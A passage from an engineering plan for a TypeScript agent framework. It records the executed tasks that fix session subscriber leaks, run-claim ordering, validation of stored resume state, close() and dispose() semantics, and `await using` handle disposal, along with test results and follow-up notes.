    - `finished_streams_leave_no_subscribers` (probe p2, first half): fails today with size 200.
    - `subscribe_until_done_leaves_no_subscriber` (probe p2, second half).
    - `acrossRuns_subscriber_stays_until_closed`: an `acrossRuns` subscriber survives a run end and leaves the set on `close()`.
    - `agent_subscriber_close_releases_it`.
    - `overflowed_subscriber_is_removed_once`: overflow then `return()` calls `onClose` once.
    - Loop conformance passes from the default loop and a custom loop.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: no (memory release only)
    - Docs pages to create/edit:
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`
  - Notes (executed 2026-12-12):
    - **What changed.** `EventSubscriber.close()` (`src/agent-session/event-subscriber.ts:118-124`) returns early once `closed` is set and calls `onClose` itself. `return()` and the overflow path now call `close()` only. No caller changed:
      - `closeRunSubscribers` and `closeSubscribers` iterate the live `Set` while `onClose` deletes from it, which is safe in JS.
      - `closeSubscribers`' trailing `clear()` is now redundant but harmless; it is left for Task 14.
      - `dispose()` already iterates a copy of `agentSubscribers`.
    - **Tests.** They are split by what each one needs:
      - In `leak-sessions.test.ts` (they read `session.subscribers`): `finished_streams_leave_no_subscribers` (N=200 `stream()`), `subscribe_until_done_leaves_no_subscriber` (N/2 = 100 `subscribe()` + `run()` rounds) and `acrossRuns_subscriber_stays_until_closed`.
      - In `event-subscriber.test.ts`: `close_calls_onClose_once`, `overflowed_subscriber_is_removed_once` and `agent_subscriber_close_releases_it`.
      - The agent's set is a closure variable, so the agent test spies on `EventSubscriber.prototype.push` while a session opens and closes. It asserts the closed subscriber is not fanned out to and the live one is.
      - Without the fix, 5 of the 6 new tests fail. (`close_calls_onClose_once` also passes on the old code, through `return()`.) With the fix, both files pass: 23/23.
    - **Loop conformance.** `bun test src` (8,410 tests, which also matches `packages/`) includes the default-loop and custom-loop conformance suites: 8,187 pass and 8 fail. None of the 8 comes from this task:
      - `host-surface-gate` fails because the uncommitted `packages/hosts/mcp-server/src/serve.ts` imports `SessionNotFoundError`, which is not on the allow-list.
      - `network-free-guard` fails because the uncommitted `packages/tools/openapi/src/__tests__/credentials-caller.test.ts` references `globalThis.fetch`.
      - The docs-demo test and the field-policy microbenchmark time out under parallel load.
      - The frontmatter timing test and three browser-package tests fail under load only; `contribution-parsing.test.ts` and `packages/tools/browser` pass alone (20/20, 135/135).
    - **Other checks.**
      - `bun run typecheck` is green.
      - `biome check` reports only an `organizeImports` assist on the two test files, which is already present at HEAD.
      - No export moved, so there is no baseline diff, and no name was retired, so no sweep was needed.
    - **For later tasks.** Task 4's "`subscribe()` on a closing or closed handle returns an already-done iterator that is never added" can call `subscriber.close()` right after construction, because `close()` now removes it.

- [x] Task 3: A run never claims the session before it can fail, and a resumed run keeps its counters
  - Acceptance Criteria:
    - Functional:
      - **K5.** In `executeRun` (`assemble.ts:806`; claim at `:863`, `try` at `:921`), every step that can throw before the `try` — `new RunLimitTracker(...)`, `session.runRedactor(...)`, `invalidateSnapshot()`, `setRunExceededHandler`, `strategyStateRuns.set` — runs before `session.activeRun = controller`. The claim and the abort bridge are set up immediately before the `try`, so a throw leaves `hasActiveRun()` false and no abort listener attached.
      - `parseAgentRunState` (`src/agent-run-state.ts:270-289`) rejects, with `AgentRunStateError("Malformed agent run counters")` / `("Malformed agent run deadline")`: a `counters` object with a missing (`repeatedToolRounds` stays optional, as the contract says), non-finite, negative, or (except `cost`) non-integer member, and a `deadlineAt` that `Date.parse` cannot read. `prepareResume` and `continue()` therefore fail before any state changes.
      - Scenario (probe `kernel-run/p4.ts` case c): a session suspends on an ask with `deadlineAt: "not-a-date"` in its stored `suspended_run` state; `resume(allow)` on another handle rejects. Today `hasActiveRun()` stays true and every later `run()` on that object fails "Agent session already has an active run". After the fix `resume()` rejects with `AgentRunStateError`, writes no claim, and the next `run()` completes.
        - *Amended at execution:* the handle must be open before the corrupt suspension lands. `openResumedSession` (`session.ts:483`) already parses a pending suspension, so with the new checks a handle opened on the corrupt branch (the probe's copy-to-a-new-store path) now fails at `agent.session({ id })` with the same error, as every other malformed field already did.
      - **K15.** `RunLimitTracker` (`src/run-limits.ts:378-470`) starts its wall clock at the restored `counters.wallTimeMs`, so `snapshot().wallTimeMs` of a resumed run is the stored value plus the time since resume (still capped at `maxWallTimeMs`). The stored `deadlineAt` keeps deciding the wall limit, as today.
    - Performance: No added work; validation is a pass over 12 counters.
    - Code Quality: No new error class; the tracker gains no option (it reads `snapshot.wallTimeMs`, which it already receives).
    - Security: A tampered or corrupt stored state fails closed before it can lock the session.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session/assemble.ts:812-886`; `src/agent-run-state.ts:266-330`; `src/run-limits.ts:366-470`; `src/agent-session/session.ts:819-866`, `:885-896`
      - `docs/agent.md` (resume), `docs/limits.md` (wall time)
    - Options Considered:
      - Move the claim inside the `try` — rejected: the `catch` would then emit `run.failed` and persist a run that never started.
      - Validate only in `RunLimitTracker` — rejected: the tracker runs after other session work; the stored state should fail at parse, where the other shape checks are.
    - Chosen Approach:
      - Build, then claim; validate at parse; continue the wall counter from the snapshot.
    - API Notes and Examples:
      ```ts
      const limits = new RunLimitTracker(resolvedLimits, { snapshot: resumed?.state?.counters, deadlineAt: resumed?.state?.deadlineAt, … });
      session.activeRun = controller; // only after everything that can throw
      ```
    - Files to Create/Edit:
      - `src/agent-session/session/assemble.ts`, `src/agent-run-state.ts`, `src/run-limits.ts`
      - `src/__tests__/run-start-claim.test.ts` (created); `src/__tests__/run-limits.test.ts`, `src/__tests__/agent-run-state.test.ts` (existing suites; new cases)
      - `src/__tests__/ceilings.test.ts`, `src/__tests__/kernel-context-engineering-retirement.test.ts` (fixtures with partial `counters` get the full set)
      - `docs/agent.md` (resume: what a malformed stored state does), `CHANGELOG.md`
    - References:
      - kernel-run K5, kernel-run K15; probe `kernel-run/p4.ts` (case c); REPORT §5 (`AgentSession` row: K5)
  - Test Cases to Write:
    - `malformed_deadline_does_not_wedge_the_session` (probe p4 c): fails today (`hasActiveRun()` true, next run refused).
    - `negative_counter_fails_resume_before_any_claim` (added: the same through the kernel, no claim entry written).
    - `corrupt_suspension_fails_the_open` (added: see the amended scenario).
    - `negative_counter_is_rejected_at_parse`.
    - `tracker_throw_leaves_no_active_run_or_listener`: a forced tracker throw; `hasActiveRun()` false and the caller's signal has no listener left.
    - `resumed_run_wall_counter_continues`: a run suspends after ~50 ms; the resumed run's `snapshot().wallTimeMs` starts at the stored value. Fails today (restarts at 0).
    - `stored_deadline_still_decides_the_wall_limit`.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — a malformed stored state now fails `resume()`/`continue()`; the reported wall counter of a resumed run
    - Docs pages to create/edit:
      - `docs/agent.md`: resume section, one sentence on malformed stored state
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`
  - Notes (executed 2026-12-12):
    - **What changed.**
      - `executeRun` (`src/agent-session/session/assemble.ts`): after the refusals, it now builds the controller, `session.runRedactor(...)`, the run metadata and `new RunLimitTracker(...)`, and calls `invalidateSnapshot()`. Only then does it bridge the abort signal and claim (`activeRun`, `activeRunId`, every `active*` field, `setRunExceededHandler`, `activeLimits`, `strategyStateRuns`), with nothing that throws between the claim and the `try`. The tracker's `onExceeded` closes over the controller, which exists before the tracker, so a deadline that is already past still aborts the run as before.
      - `parseAgentRunState` (`src/agent-run-state.ts`): `isRunCounters` requires the 11 contract counters (`repeatedToolRounds` stays optional for pre-239 states) and checks every member present, unknown ones too, with the tracker's own rule. `deadlineAt`, when present, must be a string `Date.parse` reads.
      - `RunLimitTracker.snapshot()` (`src/run-limits.ts`): `wallTimeMs` = restored `counters.wallTimeMs` + elapsed, still capped at `maxWallTimeMs`. Nothing charges the wall counter, so the restored value is the base. The tracker gained no option.
    - **Finding: the open parses first.** `openResumedSession` (`session.ts:483`) runs `pendingSuspensionOf` at open, so the probe's path (copy the entries into a new store, open, resume) now fails at `agent.session({ id })`. That is fail-closed and matches every other malformed field. The kernel tests therefore open the resuming handle before the corrupt suspension is appended (a store wrapper rewrites the `suspended_run` state on append), so `resume()` is the first reader. Scenario text amended.
    - **Tests.** The 5 new kernel tests in `run-start-claim.test.ts` all fail with the three source files at HEAD and pass with the fix. The forced tracker throw replaces `resolvedSessionLimits` on the session with `deadline: "not-a-date"` after the session tracker was built, so `checkBeforeRun` passes and `new RunLimitTracker` throws; the caller's signal is instrumented to count listeners. Unit cases: `negative_counter_is_rejected_at_parse` (`agent-run-state.test.ts`; also missing, fractional, NaN, infinite, negative cost, string, an array, and three bad deadlines), and `resumed_run_wall_counter_continues` / `stored_deadline_still_decides_the_wall_limit` (`run-limits.test.ts`).
    - **Fixtures.** Two hand-built states had partial `counters` and now carry the full set: `ceilings.test.ts` (`{}`) and `kernel-context-engineering-retirement.test.ts` (four members). `stall-detection.test.ts`'s `counters: {}` state already expects a throw (bad digest window), and the store-conformance `run_checkpoint` leg never parses.
    - **Checks.**
      - Affected suites (run-start-claim, run-limits, agent-run-state, ceilings, kernel-context-engineering-retirement, stall-detection, resume-once, session-resume, resume-gate-integrity, run-checkpoint, agent-approval-coverage): 138/138.
      - `bun test src` (`env -u CLAUDECODE`): 8,197 pass and 6 fail, all among Task 2's 8 recorded pre-existing failures (host-surface gate, network-free guard, three browser-package load failures, field-policy microbenchmark).
      - `bun run typecheck` is green. `biome check` on the changed files reports only the `organizeImports` assists already present at HEAD.
      - No export moved, so there is no baseline diff, and no name was retired, so no sweep was needed.
    - **For later tasks.**
      - Task 6 (K14): the stored-counter and stored-deadline tracker throws can no longer occur after the claim, because a resume parses the state first. An invalid *session* deadline (`resolvedSessionLimits.deadline`) still reaches the tracker, but now before `executeRun` claims. `prepareResume`'s `appendClaim` still precedes `executeRun`'s other refusals; that ordering is Task 6's.
      - Task 12 (`RunScope`): the claim block in `executeRun` is now one contiguous run of assignments right before the `try`. It is the natural place to build the scope.

- [x] Task 4: `close()` ends the live run first, a closed handle refuses work, and `dispose()` closes sessions together
  - Acceptance Criteria:
    - Functional:
      - `RuntimeAgentSession` keeps the promise of its live run (set in `runInternal`, cleared when it settles).
      - `close()` on a session with a live run aborts it with reason `{ code: "session_closed" }`, then awaits the run, bounded by `limits.backgroundSettleMs`, before the rest of today's close (children, background settle, `session.closed` per plan 247's last-handle rule, subscribers). The session leaves the agent's `openSessions` only when its run has settled; if the bound expires first, `close()` resolves and the session is removed when the run settles.
      - The run ends `aborted` with `error.code: "session_closed"`, mapped in `executeRun`'s catch as `agent_disposed` is today (`assemble.ts:972-975`). One terminal-abort predicate (`agent_disposed` or `session_closed`) drives `RunController`'s tool deny (`loop/run-controller.ts:401-421`, `:515`) and the dispatch per-call rule (`loop/dispatch.ts:22-24`, `:53`), each denying with its own code; the run ends with whichever reason came first (Task 1: `AbortController` keeps the first reason, so "dispose wins" cannot hold, and a deny keyed only on `agent_disposed` would let a signal-ignoring loop run tools on a closing handle).
      - `closeSession` order becomes: abort the live run, background settle (bounded), close children, then registry removal / `session.closed` / subscribers. Background settle before children keeps an async delegation's grace (`delegate/runtime.ts:856-859` tracks the child run as parent background work); children still close before `session.closed` (plan 232 Task 2). `session.closed` fires when the handle leaves the registry, which may be after `close()` resolved when the bound expired. The stale "removes this session's pack hooks" comment (`session.ts:977`) is corrected.
      - `subscribe()` on a closing or closed handle returns an already-done iterator that is never added to the set; `fork()` after `dispose()` throws `AgentDisposedError` (today it registers a session on a disposed agent).
      - From the moment `close()` starts, `run`, `stream`, `resume`, `continue`, `continueStream`, `steer`, `compact` and `checkout` throw `SessionClosedError` (`code: "ERR_PRISM_SESSION_CLOSED"`, exported beside `AgentDisposedError` in `src/contracts-core/agent.ts`). Reads (`entries`, `messages`, `leafId`, `contextMeter`, `limits`, `fork`) stay allowed, as Task 1 (c) confirms.
      - `agent.dispose()` closes open sessions with `Promise.allSettled` (`create-agent.ts:400`), not one after another.
      - Scenarios (probe `kernel-run/p3.ts`): (a) a run whose provider asks for one tool on each of three turns; `session.close()` 10 ms in, then `agent.dispose()`. Today `dispose()` resolves, then the run executes three tools and completes. After the fix no tool runs after `close()` begins and the run ends `aborted` / `session_closed`. (b) A run in a 500 ms tool with a store and ledger that each delay 15 ms; `agent.dispose()` at 120 ms. Today the log is `DISPOSE RESOLVED` → `append message:tool` → `ledger run:aborted`. After the fix both writes come before `DISPOSE RESOLVED`.
    - Performance: `close()` and `dispose()` wait up to `backgroundSettleMs` (default unchanged) per live run; sessions close concurrently, so dispose waits for the slowest, not the sum.
    - Code Quality: One error class, one abort code; no flag on `close()`.
    - Security: `docs/agent.md:397-406`'s promise holds: no tool executes after `dispose()` begins, including runs on handles the host closed first. A closed handle cannot start work the agent no longer tracks.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session.ts:963-996`; `src/agent-session/create-agent.ts:334-408`; `src/agent-session/session/assemble.ts:960-1039`; `src/loop/dispatch.ts:22-24`, `:53`; `src/loop/run-controller.ts:401-421`
      - `docs/agent.md:404-420`, `:520`; `src/contracts-core/agent.ts:239-252`; `src/contracts-run-state.ts:348-442` (`Session`)
      - Task 1 (b), (c); plan 247 Task 2
    - Options Considered:
      - Keep the session registered while its run is live but do not abort — rejected: `close()` is the host saying it is done; a run nobody watches should not keep spending.
      - Await the run without a bound — rejected: a provider stream that ignores its signal (K8, plan 276) would hang `close()` and `dispose()` forever.
      - Let a closed handle run again (today's behavior) — rejected: that run is outside `openSessions`, so `dispose()` and `reload()` cannot see it.
    - Chosen Approach:
      - Abort, wait bounded, deregister on settle; refuse new work once closing.
    - API Notes and Examples:
      ```ts
      const run = session.run("go");
      await session.close();          // aborts; run settles as aborted/session_closed (bounded by backgroundSettleMs)
      await session.run("again");     // throws SessionClosedError (ERR_PRISM_SESSION_CLOSED)
      ```
    - Files to Create/Edit:
      - `src/agent-session/session.ts`, `src/agent-session/create-agent.ts`, `src/agent-session/session/assemble.ts`, `src/loop/run-controller.ts`, `src/loop/dispatch.ts`
      - `src/contracts-core/agent.ts` (`SessionClosedError`, `SESSION_CLOSED_CODE`), `src/index.ts` (export)
      - `src/__tests__/session-close-active-run.test.ts` (created; named so because `network-free-guard.test.ts` treats any test file whose name contains "live" as a live-network test); `src/__tests__/agent-dispose.test.ts` and `src/testing/tool-conformance.ts` (existing; their dispose-inside-a-hook cases updated)
      - `scripts/compat-baseline/arnilo__prism.txt` (additive; `bun scripts/release.mjs gate --update-baseline`, diff in the task note); `src/__tests__/public-export-contract.test.ts` (root-export freeze updated deliberately)
      - `packages/hosts/host-builder/data/api.json`, `errors.json` (regenerate with `bun scripts/host-builder-index.mjs`)
      - Callers Task 1 (b) finds that close a handle and then use it (expected none); every one is fixed in this task
      - `docs/agent.md` (`close()`, `dispose()`, a closed handle), `docs/events.md` (`run.failed` code `session_closed`), `CHANGELOG.md`
    - References:
      - kernel-run K6, kernel-run K7, kernel-run P2; probe `kernel-run/p3.ts` (a, b); REPORT §3.5
  - Test Cases to Write:
    - `close_mid_run_then_dispose_runs_no_more_tools` (probe p3 a): fails today (three tools after dispose).
    - `dispose_resolves_after_the_aborted_runs_writes` (probe p3 b): fails today (writes after `DISPOSE RESOLVED`).
    - `closed_handle_refuses_run_with_session_closed`: one case per refused member; fails today (runs).
    - `closed_handle_still_reads_entries`.
    - `close_bound_expires_and_session_leaves_registry_on_settle`: a tool that ignores its signal for 2× the bound; `close()` resolves at the bound and `openSessions` drops the session when the run settles.
    - `dispose_closes_sessions_concurrently`: three sessions each with 100 ms background settle; dispose takes about 100 ms, not 300.
    - `closed_handle_denies_tools_from_a_loop_that_ignores_its_signal` (replaces "dispose abort wins"; Task 1).
    - `close_keeps_async_delegation_grace`: a detached delegate child finishes within `backgroundSettleMs` when its parent closes.
    - `subscribe_on_closed_handle_is_done`; `fork_after_dispose_throws`.
    - Reference host suite (`bun run --filter @arnilo/prism-agent test`) passes.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — `close()` semantics, a new error and abort code, dispose ordering
    - Docs pages to create/edit:
      - `docs/agent.md`: `close()` row and paragraph, `dispose()`, "A closed handle"
      - `docs/events.md`: `run.failed` codes
      - `CHANGELOG.md`: `## [Unreleased]`, Changed (behavior) and Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

  - Notes (executed 2026-12-12):
    - **What changed.**
      - `SessionClosedError` / `SESSION_CLOSED_CODE` (`ERR_PRISM_SESSION_CLOSED`) sit beside `AgentDisposedError` in `src/contracts-core/agent.ts`, exported from the root.
      - `loop/dispatch.ts` exports `terminalAbortCode(signal)` (`"agent_disposed" | "session_closed" | undefined`). It replaces `isDisposeAbort` and drives `RunController`'s `terminalAbort` / `terminalAbortResult` (renamed from `disposedAbort` / `disposedResult`; each denies with the signal's own code) and `executeRun`'s catch mapping.
      - `RuntimeAgentSession` tracks every run it starts in `liveRuns` (a `Set<Promise<RunResult>>`, not one promise). `runInternal` is now a sync wrapper over `startRun` that adds and removes the promise. With one slot, a refused second `run()` racing the first could overwrite the live one.
      - `closeSession` runs in this order:
        1. Abort live runs with `session_closed` (`AbortController` keeps an earlier `agent_disposed`).
        2. Wait for them within `backgroundSettleMs` (`settleWithin`, unref'd timer).
        3. `ready()`, then the background settle.
        4. Close children (now in `finally`).
        5. `leave()`: registry delete, `session.closed`, subscribers, and the parent link. It runs at once, or on run settle when a run outlived the bound.
      - The stale "pack hooks" comment is gone.
      - `assertOpen()` guards `run`, `stream`, `resume`, `continue`, `continueStream`, `steer`, `compact` and `checkout`. Generators throw on the first `next()`.
      - `executeRun` checks `session.isClosing()` right before its synchronous claim (`SessionHost` gains `isClosing()`), so a run that was awaiting its branch when `close()` began never claims.
      - `subscribe()` on a closing handle returns a closed `EventSubscriber` that is never added to the set.
      - `AgentRuntime.disposed` is set when `dispose()` starts. `fork()` checks it before the copy and again before registering.
      - `dispose()` closes sessions with `Promise.allSettled`.
    - **Finding: dispose or close from inside the run deadlocks for the bound.** A hook or tool that `await`s `agent.dispose()` (or its own session's `close()`) inside a run now waits the full `backgroundSettleMs`: `close()` waits for the run, and the run waits for the hook. Three fixtures did this and are changed to start `dispose()` and yield without awaiting it:
      - `agent-dispose.test.ts` `dispose_mid_run_executes_no_denied_tool`
      - `agent-dispose.test.ts` `custom_loop_ignoring_abort_is_denied`
      - the `gate_integrity` conformance check `dispose_is_fail_closed` (`src/testing/tool-conformance.ts`)

      `docs/agent.md` and the changelog tell hosts not to await it there. Re-entry cannot be detected without `AsyncLocalStorage`, which the kernel root does not use.
    - **Finding: a custom loop that ignores the abort and returns normally still ends `completed`.** This is true for both `session_closed` and `agent_disposed`, as before: only a thrown abort maps to `aborted`. The `closed_handle_denies_tools_…` test therefore asserts the denials only, as the dispose test does. Further Actions.
    - **Finding: a tool that ignores its signal does not hold `close()` open.** The run abandons the in-flight tool and settles. `close_bound_expires_…` holds the run with a `tool.call` hook that sleeps through the signal instead.
    - **Tests.**
      - `session-close-active-run.test.ts`: 10 cases. All pass. Before the fix, p3 (a) ran three tools after dispose and p3 (b) logged writes after `DISPOSE RESOLVED`.
      - `agent-dispose.test.ts`: 7/7.
      - `docs`, `session-close-last-handle`, `package-sessions`, `session-state-background`: 119 pass.
      - `bun run test`: workspace suites (all packages, `apps/prism-agent`), examples and build race pass. The root, gate, budget and timing stages fail only on rows outside this task, all from other uncommitted work in the tree:
        - the mcp-server host-surface import and lint findings
        - the openapi `credentials-caller.test.ts` fetch guard
        - limit-inventory rows: keyring, `MAX_SKILL_NAME_LENGTH`, `REVIEW_TIMEOUT_MS`
        - the phase54 / package-truth evidence
        - non-null budgets in governance, remote and mcp-server. This task adds none (its new test uses no `!`).
        - load-sensitive timing benchmarks
      - `bun run typecheck` passes.
    - **Budgets.** The kernel `rootExports` ceiling is exceeded by +4: +2 are this task's (`SESSION_CLOSED_CODE`, `SessionClosedError`), +2 predate it. `sourceLines` and `packedBytes` are also over, partly from this task. Not rebaselined here; the kernel-budget rebaseline goes with the release task, as for plans 241–249.
    - **Baseline diff** (`bun scripts/release.mjs gate --update-baseline`). This task adds two rows to `arnilo__prism.txt`:
      - `+. SESSION_CLOSED_CODE	const SESSION_CLOSED_CODE = "ERR_PRISM_SESSION_CLOSED"`
      - `+. SessionClosedError	class SessionClosedError extends Error { constructor(message?: string); readonly code = "ERR_PRISM_SESSION_CLOSED"; }`

      The same update also wrote rows from other uncommitted plan-253 / principal-isolation work already in the tree. Those are not attributed to this task and include `ContainedPath*`, `CredentialCaller`, `JsonSchema` `x-prism-authority`, `PackageAPI.credentials`, the `ManifestTrust*` changes, `PrincipalIsolation*`, `DriverErrorCode` `overlay_conflict` and `SessionContext.ownership`.
    - **Other updates.**
      - `public-export-contract.test.ts`: the freeze list gains both names.
      - The host-builder `api.json` and `errors.json` were regenerated.
    - **Sweep:** none. Nothing was retired: `isDisposeAbort` was module-private.
    - **For later tasks.**
      - Task 5 (`await using`): `[Symbol.asyncDispose]` can delegate to `close()` as is. An `inspect()` open-handle count reads `openSessions`, which now keeps a closing handle until its run settles.
      - Task 6: see the K14 amendment above.
      - Task 7: use `terminalAbortCode` from `loop/dispatch.ts`.
      - Task 12: `liveRuns` is per-handle state, not per-run state, so it stays on the session.

- [x] Task 5: `await using` for session handles, and an open-handle count in `inspect()`
  - Acceptance Criteria:
    - Functional:
      - `Session` extends `AsyncDisposable`; `[Symbol.asyncDispose]()` calls `close()`. `await using session = await agent.session()` closes the handle when the scope ends, including on a throw.
      - `agent.inspect()` gains `sessions: { open: number }`, the size of the agent's `openSessions` (handles, not distinct ids).
      - `docs/agent.md` states the lifetime rule: every handle stays in memory (history snapshot, package state) until `close()`; a host that opens a handle per request closes it in `finally` or with `await using`; idle eviction of long-lived handles is a host concern (the host kit's registry, plan 262), not a kernel timer.
      - The backlog entry "Close the agent's sessions on `agent.dispose()`" (`plans/backlog.md:386`) is marked delivered in the task note and in the backlog (plan 177 Task 5 added `openSessions` and the dispose close; `fork()` registers its session at `session.ts:1114-1115`).
    - Performance: n/a — one symbol method and one integer.
    - Code Quality: No kernel idle timer; no weak registry.
    - Security: n/a — no trust boundary changes.
  - Approach:
    - Documentation Reviewed:
      - `src/contracts-core/agent.ts` (`Session`, `Agent.inspect`), `src/agent/inspect.ts`, `src/agent-session/create-agent.ts:184-216`
      - Task 1 (d); plan 247 Tasks 3–4 (host registries); REPORT §3.5, §6.1 (host kit "session registry with idle TTL")
    - Options Considered:
      - Kernel idle eviction (`AgentConfig.sessions.idleCloseMs`) — rejected: the kernel cannot know a host still holds a handle, so it would close handles under live hosts; plan 247's last-handle rule makes eviction safe for package state but not for the host's reference. The host kit (plan 262) owns the TTL registry.
      - Weak references in `openSessions` with a `FinalizationRegistry` that fires `session.closed` — rejected: `dispose()` must reach every handle, and package cleanup on garbage collection is not deterministic.
    - Chosen Approach:
      - Make the right pattern one line (`await using`) and the leak visible (`inspect().sessions.open`).
    - API Notes and Examples:
      ```ts
      async function handle(request: Request) {
        await using session = await agent.session({ id: request.threadId });
        return session.run(await request.text());
      }
      agent.inspect().sessions.open; // 0 after every request
      ```
    - Files to Create/Edit:
      - `src/contracts-run-state.ts` (`Session`), `src/agent-session/session.ts`, `src/agent/inspect.ts` (`AgentInspection`, and an open-handle count in `InspectSources`), `src/agent-session/create-agent.ts`
      - `src/__tests__/session-async-dispose.test.ts` (created); `src/__tests__/agent-inspect.test.ts` (existing; new case)
      - `scripts/compat-baseline/arnilo__prism.txt` (additive; regenerate, diff in the note)
      - `docs/agent.md`, `CHANGELOG.md`; `plans/backlog.md` (the one entry's status line)
    - References:
      - kernel-run K17; REPORT §3.5; backlog "Close the agent's sessions on `agent.dispose()`"
  - Test Cases to Write:
    - `await_using_closes_the_session`: after the block `inspect().sessions.open` is back to its start and `session.closed` fired.
    - `await_using_closes_on_throw`.
    - `inspect_counts_open_handles`: two handles of one id count 2; closing one leaves 1.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — `Session` is `AsyncDisposable`; a new inspection field
    - Docs pages to create/edit:
      - `docs/agent.md`: session lifetime paragraph, `inspect()` fields
      - `CHANGELOG.md`: `## [Unreleased]`, Added
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

  - Notes (executed 2026-12-12):
    - **What changed.**
      - `Session extends AsyncDisposable` (`src/contracts-run-state.ts`) with `[Symbol.asyncDispose](): Promise<void>`. `RuntimeAgentSession` implements it as `return this.close()`. The stale `close()` doc comment ("Call after the active run settles") now states Task 4's behavior.
      - Two host-library `Session` literals had to implement it too: `packages/hosts/remote/src/session-proxy.ts` and `packages/hosts/a2a/src/proxy.ts` (each delegates to its own `close()`). The plan's file list missed them; typecheck found them.
      - `AgentInspection.sessions: { open: number }`; `InspectSources.openSessions` (a number) is passed from `create-agent.ts` as `openSessions.size`, read at call time.
      - `agents.test.ts` `session_type_has_exactly_the_documented_members` gains `typeof Symbol.asyncDispose`.
    - **Tests.** `session-async-dispose.test.ts` (`await_using_closes_the_session`, `await_using_closes_on_throw`; each checks `inspect().sessions.open` and that `session.closed` fired for the id) and `agent-inspect.test.ts` `inspect_counts_open_handles` (two handles of one id count 2, closing one leaves 1): 8/8 pass. `agents`, `public-export-contract`, `session-close-active-run`, `agent-dispose`: 141 pass. `packages/hosts` remote + a2a: 138 pass. `bun run typecheck` passes. A `{ id }` handle with no entries needs `create: true` (each open of an empty id); the docs example says so.
    - **Baseline diff** (`bun scripts/release.mjs gate --update-baseline`), `arnilo__prism.txt`, two changed rows, both this task's:
      - `AgentInspection`: `+ readonly sessions: { readonly open: number; };`
      - `Session`: `interface Session extends AsyncDisposable { [Symbol.asyncDispose](): Promise<void>; …`
      
      The gate's only reds are the kernel budget rows Task 4 recorded (`packedBytes`, `unpackedBytes`, `rootExports` +4, `sourceLines`); this task adds no root export. Rebaseline stays with the release task.
    - **Host-builder** `api.json` / `errors.json` regenerated.
    - **Docs.** `docs/agent.md`: a new "Session lifetime" subsection (the lifetime rule, `await using`, `inspect().sessions.open`, no kernel idle timer; eviction is the host's registry), the `inspect()` row and a `[Symbol.asyncDispose]()` row in the Session table. `CHANGELOG.md` Unreleased / Added.
    - **Backlog.** "Close the agent's sessions on `agent.dispose()`" marked delivered (plan 177 Task 5, plan 255 Tasks 4–5).
    - **Sweep:** none; nothing retired.
    - **For later tasks.** None.

- [x] Task 6: Refused operations change nothing: `checkout` during a run, a concurrent `run()`, a refused `resume()`
  - Acceptance Criteria:
    - Functional:
      - **K9.** `checkout()` (`session.ts:1104-1112`) throws `Error("Agent session already has an active run")` when a run is active, as `compact()` does (`:1084`), before it touches `currentLeafId`.
      - Scenario (probe `kernel-run/p5.ts` case g): first run answers; a second run calls a tool held on a gate; `checkout(<first user entry>)` 30 ms in. Today it is accepted and the branch ends `user, tool, assistant` (a tool result with no call before it). After the fix `checkout` throws and the branch is unchanged.
      - **K13.** A `run()` refused because the session has an active run (`assemble.ts:846-850`) throws without emitting `run.failed`, so the live run's run-scoped subscribers and ledger see no event under a foreign run id.
      - **K14 (re-cut by Task 1 (f)).** `prepareResume` already restores (`session.ts:895`) after its own refusals and the claim. The gap is refusals raised *after* the claim and the restore: `runInternal`'s reloading/scope/`chargeTo`/skills checks (`:953-961`) and `executeRun`'s durable `model`/`effectStore` check (`assemble.ts:821-822`), loop durability check, active-run check, session-limits check and tracker construction. Each is checked in `prepareResume` before the claim, and the session is reserved before `prepareResume`'s first await so a concurrent `run()` cannot claim it between the `:864` check and `executeRun`. A refused `resume()` writes no claim entry, leaves the suspension resumable, and leaves loaded skills and every other session field as they were.
      - Amended by Task 4: `executeRun` now also refuses a closing handle (`SessionClosedError`, right before its claim), and `resume()` checks `isClosing()` only at its start. A `close()` that begins while `prepareResume` awaits therefore lands after the claim. Check `isClosing()` again in `prepareResume` right before `appendClaim`, alongside the other refusals moved there.
    - Performance: n/a — reordering and one guard.
    - Code Quality: Each guard sits where the operation starts; no new error class (the existing active-run message, as `compact()`).
    - Security: A refused resume cannot change which skills the next run sees.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session.ts:819-866`, `:1039-1068`; `src/agent-session/session/assemble.ts:812-816`; `src/agent-run-restore.ts`
      - Task 1 (f); plan 241 Task 9
    - Options Considered:
      - Let `checkout` abort the live run — rejected: a branch change is a host action that should not silently end work.
      - Keep `run.failed` for the refused run but on a separate channel — rejected: no run started; the caller already gets the error.
    - Chosen Approach:
      - Refuse before mutating, and emit nothing for work that never started.
    - API Notes and Examples:
      ```ts
      const run = session.run("second");
      await assert.rejects(session.checkout(firstLeaf), /active run/);
      ```
    - Files to Create/Edit:
      - `src/agent-session/session.ts`, `src/agent-session/session/assemble.ts`
      - `src/__tests__/session-run-guards.test.ts` (created); tests that asserted a `run.failed` for the refused concurrent run (Task 1 names them) are updated in this task
      - `docs/agent.md` (`checkout` row), `docs/events.md` (a refused `run()` emits nothing), `CHANGELOG.md`
    - References:
      - kernel-run K9, kernel-run K13, kernel-run K14; probe `kernel-run/p5.ts` (case g)
  - Test Cases to Write:
    - `checkout_during_run_is_refused` (probe p5 g): fails today.
    - `refused_concurrent_run_emits_no_event`: a subscriber of the live run sees no `run.failed` with a new run id.
    - `refused_resume_leaves_loaded_skills_and_suspension`: a stored state that loaded skill `b`, a resume refused by a check that today runs after the claim (`RunOptions.model` on resume, or a reload in flight); `getLoadedSkillNames()` unchanged, no `run_checkpoint` claim entry, and a later valid `resume()` succeeds. Fails today.
    - `concurrent_run_cannot_claim_between_resume_check_and_start`.
    - `refused_resume_on_fingerprint_drift_leaves_state`.
